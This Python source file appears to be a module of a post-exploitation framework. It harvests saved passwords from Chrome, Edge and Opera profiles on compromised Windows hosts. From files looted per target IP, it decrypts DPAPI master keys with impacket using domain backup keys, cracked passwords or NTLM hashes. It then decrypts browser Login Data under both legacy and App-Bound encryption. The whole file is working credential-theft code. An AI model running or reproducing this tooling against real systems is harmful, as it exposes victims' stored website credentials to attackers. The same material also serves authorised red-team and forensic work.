import os
import glob
import json
import re
import subprocess
from .base import BaseModule
from .core.chromium_core import (
    extract_local_state_key,
    decrypt_chromium_with_key,
)
from .core.v20_core import has_v20_key, decrypt_chromium_v20

# (label, path parts below the user profile)
BROWSERS = [
    ('chrome',  ('AppData', 'Local',   'Google', 'Chrome', 'User Data')),
    ('edge',    ('AppData', 'Local',   'Microsoft', 'Edge', 'User Data')),
    ('opera',   ('AppData', 'Roaming', 'Opera Software', 'Opera Stable')),
    ('operagx', ('AppData', 'Roaming', 'Opera Software', 'Opera GX Stable')),
]


class Module(BaseModule):
    name = "chromium"
    description = "Chrome / Edge / Opera / Opera GX (legacy v10 + v20 ABE, all profiles)"

    def _find_login_data_files(self, base):
        """Return (files, reason) for every profile that has Login Data.

        Chrome/Edge keep it in Default/ and Profile N/; Opera may also keep a
        Login Data file directly in its profile root.
        """
        candidates = []
        direct = os.path.join(base, 'Login Data')  # Opera
        if os.path.isfile(direct):
            candidates.append(direct)
        for entry in sorted(glob.glob(os.path.join(base, '*'))):
            if not os.path.isdir(entry):
                continue
            pname = os.path.basename(entry)
            if pname != 'Default' and not pname.startswith('Profile '):
                continue
            candidates.append(os.path.join(entry, 'Login Data'))

        seen = set()
        files = []
        empty = []
        for path in candidates:
            if path in seen or not os.path.isfile(path):
                continue
            seen.add(path)
            if os.path.getsize(path) > 0:
                files.append(path)
            else:
                empty.append(path)

        if files:
            return files, None
        if empty:
            return None, f"Login Data is empty (0 bytes): {empty[0]}"
        return None, f"no Login Data in {base}"

    def _dump_raw(self, out, label, skip_banner=True):
        lines = []
        for src, stream in (("stdout", out.stdout or ""), ("stderr", out.stderr or "")):
            for line in stream.splitlines():
                s = line.strip()
                if not s:
                    continue
                if skip_banner and (s.startswith("Impacket v") or s.startswith("Copyright")):
                    continue
                lines.append((src, line))
        if not lines:
            return
        self.log_debug(f"{label} — raw output:")
        for src, line in lines:
            if src == "stderr":
                self.log_debug(f"  stderr: {line}")
            else:
                self.log_debug(f"  {line}")

    def _try_masterkey(self, mk_file, sid):
        for bk in self.backup_keys:
            self.log_info(f"{self.name}: trying .pvk {os.path.basename(bk)} for {os.path.basename(mk_file)}")
            cmd = ['impacket-dpapi', 'masterkey', '-file', mk_file, '-pvk', bk]
            try:
                out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
                m = re.search(r'Decrypted key:\s+(0x[0-9a-fA-F]+)', out.stdout)
                if m:
                    self.log_success(f"{self.name}: master key {os.path.basename(mk_file)} decrypted via .pvk")
                    return m.group(1)
                self.log_info(
                    f"{self.name}: .pvk {os.path.basename(bk)} did not decrypt {os.path.basename(mk_file)}"
                )
                self._dump_raw(
                    out,
                    f"{self.name}: .pvk {os.path.basename(bk)} did not decrypt {os.path.basename(mk_file)}",
                )
            except Exception as e:
                self.log_info(f"{self.name}: .pvk error: {e}")

        for cred in self.creds:
            if cred['type'] == 'password':
                cmd = ['impacket-dpapi', 'masterkey', '-file', mk_file, '-sid', sid,
                       '-password', cred['secret']]
                label = "password"
            elif cred['type'] == 'hash':
                cmd = ['impacket-dpapi', 'masterkey', '-file', mk_file, '-sid', sid,
                       '-key', f"0x{cred['secret']}"]
                label = "hash"
            else:
                continue
            self.log_info(f"{self.name}: trying {label} for {os.path.basename(mk_file)}")
            try:
                out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
                m = re.search(r'Decrypted key:\s+(0x[0-9a-fA-F]+)', out.stdout)
                if m:
                    self.log_success(f"{self.name}: master key {os.path.basename(mk_file)} decrypted via {label}")
                    return m.group(1)
                self.log_info(
                    f"{self.name}: {label} did not decrypt {os.path.basename(mk_file)}"
                )
                self._dump_raw(
                    out,
                    f"{self.name}: {label} did not decrypt {os.path.basename(mk_file)}",
                )
            except Exception as e:
                self.log_info(f"{self.name}: {label} error: {e}")
        return None

    @staticmethod
    def _v20_error_is_fatal(err):
        return err.startswith((
            "App-Bound key is CNG-wrapped",
            "Failed to get DPAPI_SYSTEM",
            "SYSTEM master key",
            "Failed to decrypt SYSTEM master key",
            "Failed to decrypt outer blob",
            "Failed to decrypt inner blob",
            "Failed to read Login Data",
            "v20 requires the user's PASSWORD",
        ))

    def _process_v20(self, name, local_state, login_files,
                     system_hive, security_hive, system_protect,
                     protect_dirs, results):
        self.log_info(f"{name}: v20 (App-Bound Encryption) detected")

        missing = []
        if not os.path.isfile(system_hive):
            missing.append(system_hive)
        if not os.path.isfile(security_hive):
            missing.append(security_hive)
        if not os.path.isdir(system_protect):
            missing.append(system_protect + '/')

        if missing:
            self.log_fail(f"{name}: v20 requires SYSTEM/SECURITY hives and SYSTEM Protect.")
            for m in missing:
                self.log_fail(f"  {m}")
            self.log_fail(f"{name}: collect them and re-run the module.")
            return

        if not self.creds:
            self.log_info(f"{name}: v20 requires the user's password (no creds provided)")
            return

        cred = self.creds[0]
        if cred['type'] not in ('password', 'hash'):
            self.log_info(f"{name}: v20 requires the user's PASSWORD or NTLM hash")
            return

        if self.backup_keys:
            self.log_fail(
                f"{name}: v20 (App-Bound Encryption) does not use .pvk; "
                f"a user password or NTLM hash is required."
            )

        self.log_info(f"{name}: trying v20 decryption with {cred['type']}")
        # decrypt_chromium_v20() re-derives the ABE key for each profile.
        # Keeping the public API unchanged is intentional: correctness first,
        # the extra DPAPI work is only done when several profiles exist.
        for login_data in login_files:
            res, err = decrypt_chromium_v20(
                local_state, login_data,
                system_hive, security_hive, system_protect,
                protect_dirs, cred, self.backup_keys,
                self.log_debug,
            )
            if err:
                if err.startswith("Failed to decrypt USER master key"):
                    self.log_info(f"{name}: v20 not decrypted (USER master key): {login_data}")
                elif self._v20_error_is_fatal(err):
                    self.log_fail(f"{name}: v20 failed: {err}")
                continue
            if res:
                self.log_info(f"{name}: v20 decrypted {len(res)} entries from {login_data}")
                results.extend((name, t, u, p) for (t, u, p) in res)

    def _process_legacy(self, name, local_state, login_files, protect_dirs, results):
        self.log_info(f"{name}: collecting master keys and trying Local State...")

        aes_key = None
        for pdir in protect_dirs:
            sid = os.path.basename(pdir)
            for mk_file in sorted(glob.glob(os.path.join(pdir, '*'))):
                base = os.path.basename(mk_file)
                if (not os.path.isfile(mk_file) or base in ('Preferred', 'BK-TEST')
                        or base.startswith('BK-')):
                    continue
                self.log_info(f"{name}: master key file {mk_file}")
                masterkey_hex = self._try_masterkey(mk_file, sid)
                if not masterkey_hex:
                    continue

                self.log_info(f"{name}: trying Local State with {base}")
                aes_key, err = extract_local_state_key(
                    local_state, masterkey_hex, self.log_debug
                )
                if err:
                    self.log_info(f"{name}: Local State failed: {err}")
                    continue
                if aes_key:
                    break
            if aes_key:
                break

        if not aes_key:
            self.log_info(f"{name}: no master key decrypted Local State (v10)")
            return

        for login_data in login_files:
            res, err = decrypt_chromium_with_key(login_data, aes_key, self.log_debug)
            if err:
                self.log_info(f"{name}: {login_data}: {err}")
                continue
            if res:
                self.log_info(f"{name}: v10 decrypted {len(res)} entries from {login_data}")
                results.extend((name, t, u, p) for (t, u, p) in res)

    def process(self, ip, user, user_dir):
        root = self.user_root(ip, user)
        protect_base = os.path.join(root, 'AppData', 'Roaming', 'Microsoft', 'Protect')
        if not os.path.isdir(protect_base):
            return None

        protect_dirs = glob.glob(os.path.join(protect_base, 'S-1-5-*'))
        if not protect_dirs:
            return None

        ip_root = os.path.join(self.loot_dir, ip)
        system_hive = os.path.join(ip_root, 'Windows', 'System32', 'config', 'SYSTEM')
        security_hive = os.path.join(ip_root, 'Windows', 'System32', 'config', 'SECURITY')
        system_protect = os.path.join(ip_root, 'Windows', 'System32', 'Microsoft', 'Protect', 'S-1-5-18')

        self.log_info(f"{self.name}: scanning {protect_base}")

        results = []
        for name, sub in BROWSERS:
            base = os.path.join(root, *sub)
            local_state = os.path.join(base, 'Local State')
            if not os.path.isfile(local_state):
                self.log_info(f"{name}: no Local State at {local_state}")
                continue

            login_files, reason = self._find_login_data_files(base)
            if not login_files:
                self.log_info(f"{name}: {reason}")
                continue

            self.log_info(f"{name}: scanning {base}")
            self.log_info(f"{name}: Local State = {local_state}")
            for login_data in login_files:
                self.log_info(f"{name}: Login Data  = {login_data}")

            has_abe = has_v20_key(local_state)
            try:
                with open(local_state, 'r', encoding='utf-8') as fh:
                    os_crypt = json.load(fh).get('os_crypt', {})
                self.log_debug(f"{name}: has_v20_key={has_abe}, os_crypt keys={sorted(os_crypt.keys())}")
            except Exception as e:
                self.log_debug(f"{name}: Local State parse error: {e}")

            if has_abe:
                self._process_v20(
                    name, local_state, login_files,
                    system_hive, security_hive, system_protect,
                    protect_dirs, results,
                )
            else:
                self._process_legacy(name, local_state, login_files, protect_dirs, results)

        return results
